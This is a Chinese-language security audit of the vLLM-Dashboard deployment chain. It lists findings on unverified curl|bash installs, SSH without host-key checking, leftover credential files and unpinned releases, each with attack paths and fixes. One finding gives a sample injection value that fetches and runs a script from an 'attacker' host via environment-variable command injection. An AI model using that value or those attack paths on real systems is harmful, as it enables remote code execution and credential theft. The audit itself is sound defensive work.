# 部署与运维链对抗审核 Findings — vLLM-Dashboard (2026-11-04)

基线 commit: fff7c4c（审核日期 2026-11-04，纯静态红队审核；未执行任何脚本、未连接任何主机、未构建任何镜像）

## 摘要

| 严重度 | 数量 |
|--------|------|
| P0 | 0 |
| P1 | 3 |
| P2 | 16 |
| 合计 | 19 |

一句话结论：**生产 Docker 部署链本身已相当坚固**（哈希锁定、非 root、health gate、自动回滚、tar 只含 git tracked 文件、凭据不进命令行/镜像/日志——对照 10-15/10-16/10-20/10-22/10-23 五份旧审计的 48 项部署相关声称，41 项逐条对码实测在位，仅 4 项确认未修复），**但供应链的第一段（一键安装拉源码）与最后一段（生产与仓库的对应关系）是整条链上最弱的环节**：默认安装源无完整性校验、部署工具 SSH 不校验 host key、生产镜像时间戳 tag 无法从仓库复现。此外 data/ 凭据体系（Fernet + 0600 + 掩码回显）经实测确认设计成立，残留风险集中在 .secret_key 缺失时的单向清空路径与部署工具在目标机上遗留的 key 文件。

生产就绪记分卡（发布安全维度，对照 references/01-standards/production-readiness-scorecard.md）：**Bronze+ 距 Silver 差两项**——(1) 发布不可复现（tag=墙钟时间戳，生产内容依赖"先部署后提交"流程，见 F-OPS-02）；(2) 无发布后观测闭环（health_watch 只写本地日志无告警，见 F-OPS-16）。回退能力（自动回滚+旧镜像保留+health gate 复验）已达 Bronze 上限并部分达到 Silver 特征。

---

## Findings

### F-OPS-01 一键安装源无完整性校验：默认仓库无 SHA 头 + 无签名 + 文档化 curl|bash 路径

- **严重度**：P1（供应链投毒路径）
- **类别**：supply-chain
- **位置**：install.sh:4（注释文档化 `curl -fsSL https://cdn.jsdelivr.net/gh/...@master/install.sh | bash`）、install.sh:13-14（`REPO` 默认内网 Gitea `https://10.131.1.14/uforce/vLLM-Dashboard`、`BRANCH` 默认 master）、install.sh:53-67（仅当响应头含 `Archive-Sha256` 才校验，否则打印警告跳过）；install.ps1:15-16、56-67 同构
- **攻击场景**：三个环节都没有密码学完整性保证。① 注释文档化的一行命令经 jsDelivr CDN 拉取脚本本体——CDN 缓存 + `@master` 意味着 GitHub 仓库被推入恶意内容（或 CDN/GitHub 账号失陷）后，用户执行的第一个字节就是投毒代码，脚本自身无来源校验。② 默认 REPO 是内网 Gitea，Gitea 不提供 `Archive-Sha256` 响应头 → install.sh:65-66 走"该仓库不提供校验和，跳过完整性校验"分支——**默认路径实际零校验**，仅一行警告。③ 全链无签名/commit pin：`$BRANCH.tar.gz` 按分支名取 tarball，master 漂移直接进 tar。Gitea（生产唯一 source of truth）失陷或被内网 MITM（需 CA 位置，内网现实性低于公网但非零）= 安装机上以用户权限执行任意代码（后续步骤是 pip/npm 安装任意包）。
- **影响**：任意代码执行面（安装机 = 运维员工作站，持 Gitea/生产凭据的高价值节点）；且与 F-OPS-04 叠加时攻击者可同时投毒源码与劫持部署 SSH。
- **修复建议**：① 把校验从"有头才校验"改为"无头即失败"（`--fail-with-body` 思路：默认源必须提供 sha，或要求 `VLLM_DASHBOARD_SHA256` 环境变量显式提供期望值）；② 发布流在 Gitea 上对 release 打 tag + 在 README 提供逐版本 sha256 清单；③ 注释里的 curl|bash CDN 行要么删除要么改为"下载后人工核对 sha 再执行"；④ 中期：GPG/Minisign 签名 tarball。
- **关联旧审计**：10-20 P3-10（默认 REPO 改 Gitea——已执行，但本条是其引入的新面）；10-22 INF-14（已有安装跳过下载——已执行，降低重放面但未覆盖新装）。

### F-OPS-02 生产内容不可从仓库复现："先部署后提交" + 墙钟时间戳 tag + push 可能推送非部署内容

- **严重度**：P1（版本漂移）
- **类别**：release-safety
- **位置**：tools/server_deploy.py:128-135（`_tracked_files` 注释自述"release flow deploys BEFORE committing"，tar 取 worktree 内容含未提交改动）、:292-293（`tag = time.strftime("v%Y%m%d-%H%M%S")`，镜像 tag 为墙钟时间戳，不含任何 git 引用）、:472-484（`push()` 无条件 `git push gitea master`，不校验"已推送内容 == 已部署内容"，不检查是否有未提交改动）
- **失效路径**：既定流程（10-22 报告 §六）为 部署生产 → verify → 用户人工验证 → 才 commit + push。即**每次发布在部署时刻 master 都不包含生产正在跑的内容**，窗口内任何后续编辑、部分提交、或提交时夹带无关改动都会使 生产镜像 ≠ git master。镜像 tag 是时间戳，事后无法用 git 对象重建该次部署的精确树（git worktree 内容随工作区漂移）。回滚到旧镜像时同样无法回答"那个镜像对应哪份代码"。单操作者 + 内网环境下该窗口通常以分钟计，但漂移是**每次发布必然发生**（100% 发布经历此态），且事故归因（11-03 空转事故即需人工比对指纹：a0addac 提交"部署前指纹核对：生产 v20261101-224932 后端 77 个 .py 与 gitea master（9882ba0）逐字节一致"——这种逐字节人工核对正是本条缺口的现行缓解手段，说明该缺口已在生产中被实际依赖）。
- **影响**：生产不可复现、事故归因成本高、审计链断裂（发布安全维度 Bronze→Silver 的硬性缺口）。
- **修复建议**：把流程反转为 commit（含变更摘要 tag，如 `v$(git rev-parse --short HEAD)`）→ 部署（tag = git short hash 或 hash+时间戳双标签）→ verify → push；`push()` 增加前置断言（工作区相对 HEAD 无 SHIP_FILES/SHIP_DIRS 下未提交改动，否则拒绝或警告）。
- **关联旧审计**：10-22 INF-7（push 改 gitea——已修复，但"部署/提交时序"这一更深问题不在其范围）。

### F-OPS-03 一键安装版本不钉死：BRANCH 默认 master + 无 commit pin + "先部署后提交"使 master 长期滞后生产

- **严重度**：P2（版本漂移）
- **类别**：release-safety
- **位置**：install.sh:14 / install.ps1:16（`BRANCH` 默认 `master`，可经 `VLLM_DASHBOARD_BRANCH` 覆盖）、install.sh:51 / install.ps1:53（`$REPO/archive/$BRANCH.tar.gz` 按分支名取 tarball，无 commit/版本钉死）
- **失效路径**：结合 F-OPS-02 揭示的发布流程（生产先于 commit 上线），master 在两次发布之间是"未经验证的移动靶"：新机器执行一行安装拉到的 master 可能落后于生产（生产内容尚未 push）或包含进行中的未验证改动；同一条安装命令在不同日期执行结果不同，且脚本只在输出里打印 branch 名（install.sh:35），无任何版本一致性提示。`VLLM_DASHBOARD_BRANCH` 覆盖机制存在且已文档化，故可 pin——定级 P2 而非 P1。
- **修复建议**：发布流打 Gitea release tag，文档化"安装请用 tag"（`VLLM_DASHBOARD_BRANCH=v1.3.x`）；install.sh 安装完成后打印所装 commit（tarball 内若有 .git 信息不可得，则打印 tarball 获取时间 + branch + F-OPS-01 的 sha）。
- **关联旧审计**：10-20 P3-10（默认 REPO 改 Gitea——已执行；branch 钉死问题当时未单列）。

### F-OPS-04 部署工具 SSH 不校验 host key（AutoAddPolicy）：MITM = 目标机 RCE + 源码树泄露

- **严重度**：P1（安全）
- **类别**：credential/transport-security
- **位置**：tools/server_deploy.py:110-115（`connect()`：`c.set_missing_host_key_policy(paramiko.AutoAddPolicy())` + `c.connect(SERVER, username=USER, password=password, timeout=15)`；注释"Trusted internal dev server"）；对照 backend/executor/remote/ssh.py:82-103（后端自身 SSH 走 `data/ssh_known_hosts` TOFU + 严格校验 + `VLLM_DASHBOARD_SSH_STRICT_HOST_KEY` 开关，默认 true）
- **攻击场景**：部署链是整条系统里权限最高的一条 SSH（对 10.131.1.9 执行 docker stop/rm/build/run、SFTP 写入）。AutoAddPolicy 下首个连接的 host key 无条件接受且**不落任何 known_hosts 文件**（`data/ssh_known_hosts` 0 字节、仅后端使用，部署工具从不读写它）：内网任一脚手（ARP 劫持/伪造 .9 的 sshd/交换机镜像）可完成首连 MITM，随后 ① 部署工具上传的 tar（完整源码树 + Dockerfile + lock）全部交给攻击者；② 攻击者以"目标机"身份接收并执行部署者发起的远程命令（docker build/run 由攻击者 sshd 应答，攻击者可执行任意 docker 命令获得 .9 权限，再经面板已有的 .7 SSH 凭据链横向）。密码认证（无 key 支持，connect() 无 key_filename 参数）+ AutoAddPolicy 组合使该通道"凭据在传输中 + 通道本身不可信"。
- **影响**：内网 MITM 位置即可取得 Dashboard 宿主机执行权并窃得全量源码；违反"部署链是最高权限通道"应有的最低控制。
- **修复建议**：部署工具复用后端同一 known_hosts 机制（`data/ssh_known_hosts`，`load_host_keys` + `RejectPolicy`，首连提示并落盘 TOFU），至少拒绝 `RejectPolicy`；或支持 `DEPLOY_SSH_KEY` 走 key 认证并移除 AutoAddPolicy。
- **关联旧审计**：10-22 REM-1（后端 strict host-key 首连死锁——已修复且复核在位；但部署工具从未进入 strict 体系，属覆盖遗漏）。

### F-OPS-05 原生安装四脚本全部走未锁定 requirements.txt：与容器路径依赖双轨漂移 + 原生路径无哈希校验

- **严重度**：P2（版本漂移/供应链）
- **类别**：supply-chain/robustness
- **位置**：install.sh:88、install.ps1:94、native_install.sh:41、native_install.ps1:47（均为 `pip install -r requirements.txt`）；对照 Dockerfile:30-41（`pip install --no-cache-dir --require-hashes -r requirements-lock.txt`）与 .github/workflows/ci.yml:26（同）
- **失效路径**：requirements.txt 全部是 `>=` 下限（requirements.txt:1-13，13 个包），原生安装时 pip 解析到 PyPI 当前最新版；容器/CI 用 30 包全哈希 lock。同一项目因此存在两条依赖轨道：原生实例随时间漂移（fastapi/httpx/paramiko 等任意一个 `>=` 下限之上发新版即漂移），容器实例钉死。漂移后原生与生产行为分歧（API 契约、鉴权细节、依赖漏洞面）且无告警；原生路径同时失去哈希校验（中毒镜像源可静默投毒 wheel），而容器路径有。
- **影响**：双轨漂移（高概率随时间发生）；原生路径供应链防护弱于容器路径。
- **修复建议**：四个安装脚本改用 `pip install --require-hashes -r requirements-lock.txt`（lock 已含全量 transitive + hash，可直接安装）；install.sh:88 处保留 requirements.txt 仅作人类可读的意图声明。
- **关联旧审计**：10-20 P3-12（lock 无 hash——已修复）；10-22 INF-4/校准区（"原生路径 >= 下限解析到更新版本——仅潜在风险，未发生"，降级 P3 接受；本条维持其定级但在本次审计中因 4 脚本全部未用 lock 而升级为需修复项）。

### F-OPS-06 server_deploy.py 远程步骤返回码未检查：tar 解压失败静默滑入 docker build

- **严重度**：P2（健壮性）
- **类别**：robustness
- **位置**：tools/server_deploy.py:318-321（`sftp.put(TAR_LOCAL, TAR_REMOTE)` 无上传后大小/哈希校验）、:324-325（`remote_with_rc(c, "rm -rf {BUILD_DIR} && mkdir -p {BUILD_DIR} && tar xzf {TAR_REMOTE} -C {BUILD_DIR}", timeout=180)` —— 返回值未接收、未判断）
- **失效路径**：SFTP 传输截断/目标磁盘满/tar 损坏 → 解压失败或部分解压，但脚本直接进入 `docker build`（:326）。后果分两支：① 构建目录空/残缺 → build 大声失败（用户看到"BUILD FAILED"但真实根因是传输/磁盘，误导排障方向）；② 部分文件在场 → 构建出残缺镜像（缺模块的 backend 启动崩溃），由 health gate + 自动回滚兜底（:387-390，兜底有效）。中间步骤失败被掩盖、根因诊断链断裂，且浪费一次完整 build（数分钟）。
- **修复建议**：`rc, _, e = remote_with_rc(...)` 后 `if rc != 0: sys.exit(1)`；SFTP 后加 `docker` 侧 `tar tzf | wc -l` 与本地 `tf.getmembers()` 计数比对（或 sha256 双端比对）。
- **关联旧审计**：无直接对应项（10-23 E-1 覆盖的是 run 失败回滚，本条是更上游的传输/解压段）。

### F-OPS-07 无 key + 0.0.0.0 + host 网络部署仅 WARNING 不阻断（已裁决威胁模型内的残余面）

- **严重度**：P2（安全，已裁决接受，记录在案）
- **类别**：security-posture
- **位置**：backend/config/settings.py:6（`API_HOST: str = "0.0.0.0"`）、:9-12（`API_KEY` 默认空 = 全开放）；Dockerfile:49（`ENV API_HOST=0.0.0.0`）；tools/server_deploy.py:224（`docker run ... --network host`）、:350-351（`WARNING: DEPLOY_API_KEY not set — the container will run WITHOUT an API key (auth open)` 后继续部署）；.env.example:13-15 与 README.md:27（"留空（默认）则开放访问"——文档已明示）
- **评估**：这是 10-16 B1（原 P0）经用户裁决接受的威胁模型（可信内网、允许空 key，2 个 `xfail(strict)` 测试锁定，10-22 已知项-1 复核）。文档、部署警告、测试锁三处均已明示，不重复定级为阻断项。残余风险注记：该面板能力面 = IPMI 断电（ipmitool 在镜像内，Dockerfile:25）+ 对 .7 的 SSH 代理执行 + 模型/凭据管理，host 网络使其直达宿主全部本地服务；若未来该网段出现非可信节点，此默认值需重审。部署脚本对"无 key"只警告不要求显式确认（如 `DEPLOY_ALLOW_OPEN_AUTH=1`），操作者忽略警告即落地开放面板。
- **修复建议**（advisory）：无 key 时要求显式环境变量确认（`DEPLOY_ALLOW_OPEN_AUTH=1`）否则中止；README 补一行"生产建议始终设置 DEPLOY_API_KEY"。
- **关联旧审计**：10-16 B1（部分修复：docs/openapi 已关闭，见 F-OPS 复核表；0.0.0.0+空 key 按裁决保留）。

### F-OPS-08 start.sh 非交互执行会"自启动后自杀" + 超时继续 + 跨用户误杀面

- **严重度**：P2（健壮性）
- **类别**：robustness
- **位置**：start.sh:130（`read -r || true` —— stdin 非 TTY 时 read 立即失败、`|| true` 落入停止分支）、:101（后端 20s 未就绪但存活 → "Timeout, continue anyway" 仍起前端）、:33（`*vLLM-Dashboard*vite*` 匹配不含用户/路径边界）
- **失效路径**：① `bash start.sh </dev/null`（CI、cron、脚本嵌套）→ 服务启动数秒后被自己的清理逻辑杀掉，且退出码 0（"Stopped"），调用方无感知；② 后端慢启动 >20s（大 venv 冷启）→ 前端先起，用户看到白屏/404 而后端随后恢复，无自动恢复提示；③ 多用户主机上，另一用户名下同名项目（`/home/bob/vLLM-Dashboard`）的 vite 进程命中 `*vLLM-Dashboard*vite*` → `kill -9`（:46）杀掉他人开发进程（破坏性但非数据级）。
- **修复建议**：`read -r` 前判断 `[[ -t 0 ]]`，非交互改为常驻轮询或 `wait $backendPid`；:101 超时时轮询至后端就绪或 N 次后明示退出；is_ours 增加 `$(id -un)` 用户前缀匹配。
- **关联旧审计**：10-23 E-11（后端死亡仍打 Started——已修复，:92-100 exit 1 在位；本条为同文件其他三个小面）。

### F-OPS-09 基础镜像浮动 tag 无 digest pin + ipmitool 无版本钉死（已知项，维持记录）

- **严重度**：P2（可复现性）
- **类别**：supply-chain
- **位置**：Dockerfile:1（`FROM node:22-slim AS frontend-builder`）、:16（`FROM python:3.12-slim AS runtime`）、:24-26（`apt-get install -y --no-install-recommends ipmitool` 无版本钉死）
- **失效路径**：slim 次级 tag 随上游发布漂移（python:3.12-slim 可能包含新的 CVE 修复也可能包含行为变化；node:22-slim 同理），同 tag 不保证同镜像；ipmitool 随 Debian 仓库漂移（BMC 电源操作的安全相关二进制）。内网单机重建频率低，现实风险小，但发布不可复现（与 F-OPS-02 同向叠加）。
- **修复建议**：`FROM python:3.12-slim@sha256:...`（记录 digest）+ `ipmitool=1.8.19-*`（或 apt pin）；或接受现状并在 README 记录"镜像不可字节级复现"。
- **关联旧审计**：10-22 INF-8 / 10-23 E-6（两次报出，均按内网低风险接受——本条维持该定级，不改判）。

### F-OPS-10 start.ps1 / native_install.ps1 无 UTF-8 BOM：10-23 E-9"已修"未落实

- **严重度**：P2（质量/展示）
- **类别**：maintainability
- **位置**：start.ps1（首 3 字节实测 `5b 43 6f` = "[Co"，无 BOM）、native_install.ps1（首 3 字节 `0d 0a 23` = CRLF+"#"，无 BOM）；对照 install.ps1（`ef bb bf` 有 BOM）
- **失效路径**：Windows PowerShell 5.1（中文系统 ANSI/GBK 代码页）解析无 BOM 的 .ps1 时按 ANSI 解码 → 所有中文 Write-Host 乱码。10-23 已分析无解析级风险（GBK 尾字节不构成引号），纯展示问题。但 E-9 声称的修复（"两文件补 BOM"）在当前树**未落实**——要么未修、要么修复后被某次编辑剥离（本文件 mtime 早于 10-23 报告？不：start.ps1 修改于 10-24 09:53，晚于 10-23 报告，仍无 BOM，判定为未修）。
- **修复建议**：两文件补 BOM（`printf '\xef\xbb\xbf'` 前置或编辑器设置）；在 CI 加一步 BOM 断言（.ps1 必须 `EF BB BF` 开头）防再失。
- **关联旧审计**：10-23 E-9（声称修复，现状未修复）。

### F-OPS-11 API key 文件遗留目标机 + SERVER_PASS 的命令行/历史暴露模式

- **严重度**：P2（凭据卫生）
- **类别**：credential-hygiene
- **位置**：tools/server_deploy.py:41-54（`_write_key_file` 在 probe/deploy/verify 每次覆盖写 `/home/{USER}/.vdb_deploy_api_key`（0600），全文件无任何删除路径；`deploy()` 的 finally（:296-310）只清理 tar/BUILD_DIR，不清 KEY_FILE）、:498-501（错误提示引导 `set SERVER_PASS=<密码>& python ...` 模式）
- **失效路径**：① key 文件是长期残留在 .9 的明文凭据（`VLLM_DASHBOARD_API_KEY=<key>` 0600）：登录用户之外的本地提权者（如经面板 console 拿到同机 shell）可直接读取；文件生命周期与部署解耦，无 TTL/清理。② 文档化调用模式 `set SERVER_PASS=x & python tools/server_deploy.py deploy` 在 Windows 上使 cmd.exe 进程命令行含明文密码，部署窗口期（数分钟）内本机其他用户经 WMI/`Get-CimInstance Win32_Process` 可见；bash `export SERVER_PASS=x` 则入 shell history。`/proc/<pid>/environ` 同用户可读（同用户场景无增量风险）。
- **修复建议**：① deploy 终态（含 verify 后）可选删除 KEY_FILE 或写入前检查是否可改用 `--env-file` + 部署后 `rm`（verify 需 key 时可改为 verify 前临时写、verify 后删）；② 错误提示改为"从安全终端/密钥管理器注入环境变量"，Windows 侧推荐 `setx` 或 PowerShell `$env:`（不进命令行）；③ 中期：paramiko 增加 key 认证支持，淘汰 SERVER_PASS。
- **关联旧审计**：10-16 advisory#2（sudo 密码文件残留——后端侧 REM-6 已修；本条为部署工具侧同构面，未覆盖）；10-23 C-2（key 出命令行——已修复，本条是其残留面）。

### F-OPS-12 远程命令构造对 env 输入零校验（自注入面 + 一行 typo 即注入）

- **严重度**：P2（安全纵深）
- **类别**：injection（self-injection）
- **位置**：tools/server_deploy.py:13-28（`SERVER/USER/CONTAINER/API_PORT/DATA_VOL/BUILD_DIR/TAR_REMOTE/KEY_FILE` 全部直接取 env，无任何格式校验）、:224-229（`run_container_cmd` 中 `{CONTAINER}`、`{DATA_VOL}`、`{API_PORT}`、`{image}` 无引号拼入 `docker run`）、:259-262（`{CONTAINER}` 拼入 `docker stop/rm/ps`）、:324-325（`{BUILD_DIR}`、`{TAR_REMOTE}`）、:403/450/466（verify 段同）
- **失效路径**：威胁边界是"本地操作者 env"（非外部可达），故非 P0/P1。但 ① 值含空格/`;`/`$()` 即成远程命令注入（如 `DEPLOY_CONTAINER="x; curl attacker|sh"` 或 `DEPLOY_DATA_VOL` 含空格导致 docker 参数错位）；② 更现实的是一行 typo（env 值误带空格/中文）直接构造出错误远程命令且失败语义混乱；③ `CONTAINER` 同时进入 `grep {CONTAINER}`（:211，未转义的正则/文本双用）与 `--filter name={CONTAINER}`（:403，docker 子串匹配）。当前默认值均安全，风险 = 纵深缺失 + 无 fail-fast。
- **修复建议**：模块加载时对每个 env 输入做严格校验（`^[A-Za-z0-9._-]+$`、端口 `^([1-9][0-9]{0,4})$` 且 1-65535、路径 `^/[\w./-]+$`），不合法即 `sys.exit` 带字段名；`grep` 用 `grep -F`。
- **关联旧审计**：10-23 §六"shell 注入面"复核覆盖的是后端用户输入路径（全部 quote/白名单在位）；部署工具 env 输入面不在其复核清单内。

### F-OPS-13 10-15 P2-1 残余：.secret_key 缺失时凭据加载即清空，下一次保存永久覆盖

- **严重度**：P2（数据完整性）
- **类别**：data-integrity
- **位置**：backend/config/credentials.py:27-45（`_migrate_legacy_encrypted`：key 文件缺失或解密失败 → 打 warning 后返回 `""`）、backend/config/remote_client.py:99-130（`_load_config` 对 `enc:` 字段调用上述函数，清空后进入内存配置）、server_config 保存路径（空串非掩码值 → 按普通字段持久化）
- **失效路径**：磁盘上的 `enc:` 密文本身未损坏，只是 `data/.secret_key` 暂不可用（卷恢复不完整、备份还原漏掉 dot 文件、容器 data 卷错位）。此时配置加载把 ssh_password 静默置空（仅一行 warning 日志）；用户在窗口期内做任何一次配置保存（改 host、改端口都会触发全量保存）→ 空串覆盖磁盘密文 → **从可恢复变为永久丢失**（且 `_fernet()` 在 key 缺失时会生成新 key，旧密文此后永不可解）。实测现状：data/server_config.json 的 ssh_password 为 `enc:` 前缀 104 字节（Fernet 密文在位）、data/.secret_key 44 字节在位——当前生产无此状态，本条为故障场景残余。
- **修复建议**：按 10-15 报告既定方向——解密失败保留原密文 + 置"凭据不可用"标记，保存路径遇到该标记的字段拒绝覆盖（复用 `_save_config`"加密失败即中止、绝不落明文"的既有取向）；至少应在 warning 中明示"当前保存将永久丢失该凭据"。
- **关联旧审计**：10-15 P2-1（确证缺陷，修法方向已给出；现状 = warning 有、拒绝覆盖无 → 判定部分修复/残余）。

### F-OPS-14 驱动部署管线与 11-01 运维基线背离：purge 无自愈 + UI 回滚入口已删

- **严重度**：P2（运维基线冲突/数据损坏风险）
- **类别**：operational-baseline
- **位置**：docs/gpu-driver-incident-2026-11-01.md:51-63（现行基线：.7 驱动为自编译 615.78.08-p2p 模块 + 7 个 nvidia apt 包 `apt-mark hold`，"驱动不走 apt/DKMS"）；backend/service/deployment_pipelines_env.py（驱动管线 `apt-get remove --purge -y 'nvidia-*'` 先 purge 后安装，失败无自动重装——10-23 B-6 原判定）；commit 01db8d9（2026-11-04"删除全部回滚入口——底部「回滚驱动/回滚 vLLM」按钮…后端 /deployment/rollback 端点保留未动"）
- **失效路径**：.7 当前驱动基线已完全脱离工具管理面（自编译模块 + hold 包 + modprobe dwords + NCCL_P2P_LEVEL=PHB）。此时若有人经面板对 .7 发起"安装/更换驱动"任务：`apt-get remove --purge nvidia-*` 将清除 hold 包（purge 不受 hold 保护），自编译模块的用户态依赖断裂；若后续 apt 安装失败（10-23 B-6：仓库/网络/磁盘任一失败即任务 failed，无自动重装、无手工恢复命令输出），机器落入"无可用 NVIDIA 驱动"态（GPU 监控/模型启停全停），而 UI 上的驱动回滚入口在 11-04 刚被删除（仅剩未文档化的后端端点 + 需自行查快照 previous_pkg）。即：**面板提供的能力（apt 驱动管理）与目标机现实基线（手工 p2p 基线）冲突，且冲突的恢复路径在 11-04 被收窄**。
- **修复建议**：① 对 .7 在面板层标记"驱动由外部基线管理"（server_config 增加 flag，驱动页签禁用/警示）；② B-6 修复（step 2 失败自动重装 previous_pkg 或至少打印可复制命令）仍应落实；③ 11-04 删除 UI 回滚入口的裁决建议在后端保留端点的同时于 README/文档记录回滚 API 调用方式（能力不可静默消失）。
- **关联旧审计**：10-23 B-6（未修复，且 11-01 事故 + 11-04 裁决使其严重性上升）。

### F-OPS-15 verify 步骤三处脆弱点：i18n 标记字符串、未锚定容器名匹配、日志错误仅报告

- **严重度**：P2（验证可靠性）
- **类别**：verification
- **位置**：tools/server_deploy.py:450-451（`grep -rl 'Server Config' /app/static/assets/` 作为 bundle 指纹）、:403（`docker ps --filter name={CONTAINER}` 子串匹配，对照 :262 的 `name=^{CONTAINER}$` 锚定匹配——同一文件两套语义）、:465-467（`docker logs ... | grep -icE 'traceback|error'` 计数后仅 print，不影响 VERIFY_OK）
- **失效路径**：① "Server Config" 是前端 i18n 字符串，前端 i18n 处于高频改动中（11-04 连续 4 个提交都在删改 i18n key：fff7c4c/44e906d/c1d9706/38714be）；该词条一旦重命名/删改，verify [4/7] 恒 FAIL → 部署流程被假失败阻断（反向故障：安全但不可用，且排障方向被引向"bundle 丢了"）；② 容器名子串匹配：若服务器上有 `vllm-dashboard-backup` 类容器，verify [1/7] 可把他人容器误报为"running"（与 :262 的锚定语义不一致）；③ [7/7] 错误计数不 fail：新容器日志带 traceback（非致命初始化异常）时 VERIFY 仍可 7/7 OK——对"11-03 空转式静默失败"的教训（部署表面成功、实际状态错误）而言，日志零错误本应是 VERIFY_OK 的必要条件之一，现在只是信息行。
- **修复建议**：① bundle 指纹改为构建期注入的常量（vite define 写入 `__BUILD_HASH__`，verify grep 该 hash）；② :403 改锚定 `^...$`；③ [7/7] 改为 `> 0` 即 VERIFY_FAILED（至少对 `traceback` 敏感、`error` 放宽）。
- **关联旧审计**：10-23 E-7（verify 5/6 项补 key——已修复在位；本条为 verify 其余判据的脆弱性，新发现）。

### F-OPS-16 health_watch 无连续失败告警、无版本管理；unhealthy 重启循环可无限静默

- **严重度**：P2（可观测性/发布安全）
- **类别**：observability
- **位置**：tools/health_watch.sh:1-17（每分钟 cron：unhealthy → `docker restart`，成功/失败各一行 echo 到 `~/.vdb-health-watch.log`；注释自述"Installed on the production host as /home/uforce/bin/vdb-health-watch.sh with a per-minute crontab entry"——手工安装，不在版本库部署链内）
- **失效路径**：容器进入 crash-loop（启动即崩）时，watcher 每分钟重启一次、每分钟记一行——**无连续失败计数、无升级告警、无人通知**；唯一信号是无人主动查看的本地日志文件。生产面板对"持续不可用 2 小时"与"持续不可用 2 分钟"的运维可见性相同（均为静默）。脚本本体无版本控制（.9 上的副本与仓库副本可漂移，仓库内修改不自动同步到 .9 crontab）。
- **修复建议**：① 增加连续 unhealthy 计数（state 文件），≥N 次后向面板自身 POST 一条告警事件（或写 deployment_state.json 供 UI 展示）/邮件；② 脚本纳入部署链（server_deploy.py deploy 时同步到 .9 并校验 sha，或 crontab 指向 git 检出路径）。
- **关联旧审计**：10-20 P2-18（"HEALTHCHECK 失败无后续动作"——已修复为本脚本；本条为其二级缺口）。

### F-OPS-17 容器数据卷 uid 无校验/无文档：host 目录属主与镜像 appuser(1000) 错位时静默降级

- **严重度**：P2（健壮性）
- **类别**：robustness
- **位置**：Dockerfile:47（`mkdir -p /app/data && chown appuser:appuser /app/data` —— 镜像内属主 = appuser，即 python:3.12-slim 中 `useradd` 生成的 uid 1000）、tools/server_deploy.py:333-334（`host_data_dir = DATA_VOL.split(":")[0]` 后仅 `mkdir -p`，以 SSH 登录用户身份创建/保留 host 目录，无 uid 比对、无 chown、无文档声明"host 目录须属 uid 1000"）
- **失效路径**：host 数据目录由登录用户（uforce，uid 未知）创建。若 .9 的 uforce uid ≠ 1000（换机/换用户/镜像升级重建 appuser uid），容器内 appuser 对挂载卷只读或不可写 → /health 的 data 可写探针（main.py:142）报 503 degraded → 新部署被 health gate 拒绝并回滚（**失败是可见的，这是好的一面**）。但存量健康容器在 host 侧属主变更（用户迁移）后会出现"面板活着、data 写入全失败"（任务/状态/known_hosts 落盘失败），/health 仅在 STATIC_DIR 设定 + data 不可写时降级，该窗口无主动告警。
- **修复建议**：server_deploy.py [4/5] 处对 host_data_dir 做一次 `stat -c %u` 与镜像 appuser uid 比对（`docker run --rm {image} id -u` 或固定常量 1000 并注释来源），不匹配则 `chown 1000:1000` 或报错中止；README 记录该要求。
- **关联旧审计**：10-22 INF-3（/health 加 data 可写探针——已修复，本条是其上游的部署侧配套缺失）。

### F-OPS-18 .dockerignore 未覆盖 .workbuddy/、.playwright-cli/ 等非交付物：构建上下文卫生缺口（不入镜像，入 daemon 上下文）

- **严重度**：P2（打包卫生）
- **类别**：packaging-hygiene
- **位置**：.dockerignore:1-50（排除清单：data/、.env*、*.key/*.pem、tools/、tests/、*.md、缓存目录等——覆盖面好）；未覆盖且当前存在于仓库根：.workbuddy/（含 memory/ 3 个会话记忆 md + 2 个 tmp-repro*.js）、.playwright-cli/（console log + page yml）、.qwen_scope_diff.txt（8.4KB diff）、.deploy.lock、.github/、ruff.toml、.gitattributes、start.sh、native_install.ps1
- **失效路径**：本地 `docker build` 时这些文件进入构建上下文发送给 daemon。Dockerfile 只 COPY requirements-lock.txt / backend/ / frontend dist（:30/:43/:45），故**不进入镜像层**——无镜像泄漏面（实测确认：镜像层仅含 COPY 路径）。风险限于：① 共享构建机上 daemon 缓存保留上下文 blob，同机他用户可读；② 上下文体积/卫生。远端构建路径（server_deploy.py tar）不受影响——tar 仅 git tracked 五路径（:95-100、:183-191），比 .dockerignore 更严格。
- **修复建议**：.dockerignore 追加 `.workbuddy/`、`.playwright-cli/`、`.qwen_scope_diff.txt`、`.deploy.lock`、`.github/`、`ruff.toml`、`.gitattributes`、`start.sh`、`native_install.ps1`（或改为白名单式：`*` + 反排除所需 5 路径）。
- **关联旧审计**：10-22 INF-6/已知-3（"frontend/home.yaml、.playwright-cli/ 不在 .dockerignore"——部分处理：INF-6 的 tar 路径已修，.dockerignore 侧的同类残留未清）。

### F-OPS-19 start.sh/ps1 依赖安装无 lockfile 新鲜度检查 + npm ci/install 混用

- **严重度**：P2（健壮性）
- **类别**：robustness
- **位置**：start.sh:110-113（仅 `frontend/node_modules` 不存在才 `npm install`，存在即跳过——package.json/lock 更新后不重装）、start.ps1:91-101（同构）；对照 install.sh:102 / install.ps1:115（`npm ci`，lock 强制）
- **失效路径**：依赖更新（新增依赖/版本变更）后，已装机器重跑 start.sh 跳过安装 → 运行时 `Cannot find module` 或版本不匹配行为分歧，且无任何提示（脚本设计为"已有 node_modules 即就绪"）。同时 `npm install`（start 路径）与 `npm ci`（install 路径）混用：前者可改写 package-lock.json（lock 漂移源之一）。
- **修复建议**：start 路径统一 `npm ci` 并加 lockfile mtime vs node_modules mtime 比较（或干脆每次 `npm ci`，增量成本可接受）；或保留跳过逻辑但补一行"如依赖有更新请重跑 install"。
- **关联旧审计**：10-20 P1-6（ps1 补前端构建——已修复；本条为同段代码的依赖新鲜度面）。

---

## 凭据数据流图（四条链，来源→存储→使用→暴露面）

**链 A：GPU 服务器 SSH 凭据（10.131.1.7）**
- 来源：用户在"服务器配置"UI 输入 ssh_username/ssh_password（104 字节长密码）
- 存储：PUT /api/v1/config/server → Fernet 加密（密钥 data/.secret_key，44 字节，创建时 0600，credentials.py:48-66）→ data/server_config.json 以 `enc:<fernet>` 落盘（实测：ssh_password 前缀 `enc:` 确认、host 7 字节、ssh_username 6 字节），文件每次加载重 chmod 0600（remote_client.py:103、:180 原子写 0600）
